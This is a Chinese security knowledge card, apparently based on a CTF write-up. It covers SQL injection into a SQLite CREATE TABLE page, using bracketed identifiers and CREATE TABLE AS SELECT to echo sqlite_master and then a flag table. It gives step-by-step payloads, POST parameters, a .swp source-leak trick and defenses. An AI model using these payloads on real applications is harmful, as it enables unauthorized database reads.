---
id: web-generic-sqli-sqlite-ddl-create-table-as-select-identifier-injection
title: SQLite 建表页 DDL 标识符注入：表名写 t AS SELECT sql [、类型写 ] FROM sqlite_master; 吞掉后续语句，借 CREATE TABLE AS SELECT 回显 schema 再拖 flag
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-create-table-as-select-identifier-bracket-injection
tags:
- sqli
- sqlite
- ddl-injection
- identifier-injection
- create-table-as-select
- sqlite-master
- ctf
- php
- source-leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V964
  verified_at: '2026-11-18T08:23:08+08:00'
  notes: 已对照原文全文与图16-18核对：建表拼接 CREATE TABLE {} (example1 TEXT, example2 TEXT, `$column` $type)、filter() 黑名单与 1-32 长度限制、反引号可被 [] 替代、payload1 表名 t AS SELECT sql [ / 列名 abc / 类型 ] FROM sqlite_master; 及等价语句、payload2 换 flag 字段/表、.index.php.swp 源码泄漏、config.php 注入 flag 表均与原文一致；图17回显 CREATE TABLE flag_YOU_c4nt_GUESS (flag_ThE_C0lumn TEXT)，图18回显 flag 值（卡内以占位符）。修正两处：表名 payload 长度 16→17（实际 17 字符）；POST 参数示例 columns[0][type=] 笔误补为 columns[0][type]=]。PDO query 只执行第一条语句的说明与原文 query vs exec 差异一致。通用 DDL 注入无组件版本语义，affected_versions 为空正确。未验证点：未复现题目，filter() 实现原文未给出。
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-ddl-create-table-as-select-identifier-injection/
draft: false
kb_aliases:
- CREATE TABLE AS SELECT 注入
- 建表页 SQL 注入
- 方括号标识符绕过
- SQLManager
- 表名/列名/列类型注入
- DDL 注入读 sqlite_master
---

## 一句话结论

当应用把用户提交的表名、列名、列类型直接拼进 `CREATE TABLE` 语句时，即使列名被反引号包裹、参数还有黑名单过滤，也可以把表名写成 `t AS SELECT sql [`、列类型写成 `] FROM sqlite_master;`，让 SQLite 的方括号标识符把后半段 DDL 整体吞成别名，使整句等价于 `CREATE TABLE t AS SELECT sql FROM sqlite_master`；`PDO::query` 只执行第一条语句、忽略末尾多出的 `);`，新建的 `t` 表随后被首页 `SELECT * FROM t` 回显，即可读出 flag 表名与列名，再换表达式把 flag 值拖出。

## 原理

- **注入上下文**：建表逻辑拼接为 `CREATE TABLE {$tName} (example1 TEXT, example2 TEXT, \`$column\` $type);`；表名 `{$tName}` 未加引号、列名被反引号包裹、列类型 `$type` 直接落地，三处均可注入，且各自有 1–32 字符与 `filter()` 黑名单限制。
- **方括号是 SQLite 兼容的标识符引用**：`[ ... ]` 与反引号、双引号同属被引号包裹的 identifier，内容原样作为标识符名（可含空格、括号、反引号及关键字）。原文用表名末尾的 `[` 与列类型开头的 `]` 配对，把中间由应用拼进来的 `(example1 TEXT, example2 TEXT, \`abc\`` 全部包进一个标识符，使其不再是 SQL 语法结构。
- **别名吞掉尾随语句**：SQLite 支持 `SELECT expr alias`（省略 AS）。拼接后语句为：
  `CREATE TABLE t AS SELECT sql [ (example1 TEXT, example2 TEXT, \`abc\` ] FROM sqlite_master;);`
  方括号整体被当作 `sql` 列的别名，实际执行 `CREATE TABLE t AS SELECT sql FROM sqlite_master`，把 `sqlite_master.sql`（每张表的原始建表语句）写入新表 `t`。
- **为什么末尾 `);` 不报错**：PDO SQLite 的 `query()` 走 `sqlite3_prepare`，只编译执行第一条完整语句，分号后的残余 `);` 不会被解析执行；这也解释了同一篇原文中 `ATTACH DATABASE` 写文件必须用 `exec()`（支持多条堆叠）而 `query()` 不行的差异。
- **数据回显**：建表完成后 `$_SESSION['database']` 指向该库，首页执行 `SELECT * FROM \`{$tName}\`` 并逐行渲染，`sql` 列内容（flag 表的建表语句/flag 值）直接显示在页面上。
- **过滤绕过**：`filter()` 的实现原文未给出，作者实测 `[]` 可以替代反引号完成标识符包裹；表名注入串 `t AS SELECT sql [` 长 17、列名 `abc` 长 3、类型 `] FROM sqlite_master;` 长 21，均在 1–32 的长度限制内。

## 触发条件

- PHP + PDO SQLite 的建表功能，表名/列名/列类型来自用户输入并直接拼接（无参数化、无标识符白名单）。
- 有源码或可推断拼接格式（原文通过 `view-source:.../.index.php.swp` 下载 vim 交换文件获得源码）。
- `filter()` 黑名单未覆盖 `[`、`]`、`AS`、`SELECT`、`FROM` 等组合；表名/列名/类型长度限制足够放入 payload。
- 建表后页面会查询并展示新表内容（本案例首页 `SELECT * FROM t`），形成回显。

## 利用步骤

1. 获取源码：请求 `/.index.php.swp` 等备份/交换文件，确认建表语句拼接方式、字段长度与过滤逻辑；从 `config.php` 可知 flag 表与字段在库中但名字未知。
2. 确定注入构造：表名 `t AS SELECT sql [` + 列名 `abc` + 类型 `] FROM sqlite_master;`，使原句变为 `CREATE TABLE t AS SELECT sql [ ... ] FROM sqlite_master;);`。
3. 提交建表：POST `table_name=t AS SELECT sql [&columns[0][name]=abc&columns[0][type]=] FROM sqlite_master;`（实际表单参数名按源码为 `table_name` 与 `columns[0][name]`/`columns[0][type]`），数据库中被创建出表 `t`。
4. 打开首页，页面 `SELECT * FROM t` 回显 `sqlite_master.sql`，得到 `CREATE TABLE \`flag_Y0U_c4nt_GUESS\` (\`flag_ThE_C0lumn\` TEXT)`。
5. 第二轮把 SELECT 表达式换成 flag 字段、FROM 换成 flag 表：表名 `t AS SELECT flag_ThE_C0lumn [`、列名 `abc`、类型 `]FROM flag_Y0U_c4nt_GUESS;`，建表后首页回显 flag 值。
6. 若过滤拦截关键字，可调整大小写/注释/方括号别名位置，或改用其他标识符引用方式（反引号/双引号），保持“用引号包裹的 identifier 吞掉尾部语法”的核心。

## PoC

第一轮（读 schema）：

```text
table_name = t AS SELECT sql [
columns[0][name] = abc
columns[0][type] = ] FROM sqlite_master;
```

最终拼接：

```sql
CREATE TABLE t AS SELECT sql [ (example1 TEXT, example2 TEXT, `abc` ] FROM sqlite_master;);
-- 等价于
CREATE TABLE t AS SELECT sql FROM sqlite_master;
```

页面回显（示例）：

```text
(example1 TEXT, example2 TEXT, `abc`
CREATE TABLE `flag_Y0U_c4nt_GUESS` (`flag_ThE_C0lumn` TEXT)
```

第二轮（读 flag）：

```text
table_name = t AS SELECT flag_ThE_C0lumn [
columns[0][name] = abc
columns[0][type] = ]FROM flag_Y0U_c4nt_GUESS;
```

最终拼接：

```sql
CREATE TABLE t AS SELECT flag_ThE_C0lumn [ (example1 TEXT, example2 TEXT, `abc` ]FROM flag_Y0U_c4nt_GUESS;);
-- 等价于
CREATE TABLE t AS SELECT flag_ThE_C0lumn FROM flag_Y0U_c4nt_GUESS;
```

首页回显 flag 值（原文为 `flag{...}` 形式）。

## 变体与关联

- **无源码时**：按常见建表拼接格式逐个位置试 `[`/`]` 配对与报错回显，先确认 `CREATE TABLE ... AS SELECT` 是否可执行，再枚举 `sqlite_master`。
- **其他标识符引用**：SQL Server 使用 `[]` 原生标识符，MySQL 用反引号，PostgreSQL 用双引号；同类“闭合标识符吞掉后续语法”的思路可迁移，但转义规则与是否允许 `CREATE TABLE AS SELECT` 不同。
- **与其他 SQLite 卡的边界**：本卡是 DDL 上下文里的标识符注入 + `CREATE TABLE AS SELECT` 回显，不依赖 `union` 回显位；库内 `randomblob` 时间盲注、`sqlite_master` union 枚举卡针对的是普通 `SELECT` 注入点。

## 检测与防御

- 标识符（表名/列名/类型）不能参数化，必须用严格白名单或固定映射；对用户提交值用数据库驱动的正确引用函数转义（SQLite 的 `"..."` 双写引号），不要自行拼接反引号。
- 输入校验拒绝 `[`、`]`、`AS`、`SELECT`、`FROM` 等组合并对长度做语义校验；建表操作限制在受控库文件与受限数据库账号下。
- 关闭生产环境源码备份/交换文件（`.swp`、`.bak`、`~`）的下载，清理 Web 目录；建表后展示逻辑应对表名做白名单，避免把任意新表内容回显。
- 监控异常的 `CREATE TABLE ... AS SELECT`、`sqlite_master` 访问与非预期的新表创建。

## 备注

- 原文为 i春秋SQLManager 题解：先通过 `.index.php.swp` 拿到源码，再在 `table_name`/`columns[][name]`/`columns[][type]` 三处构造注入；卡内 flag 值以占位符表示。
- `filter()` 具体实现原文未给出，`[]` 可替代反引号仅为作者实测结论；卡内已注明该边界。
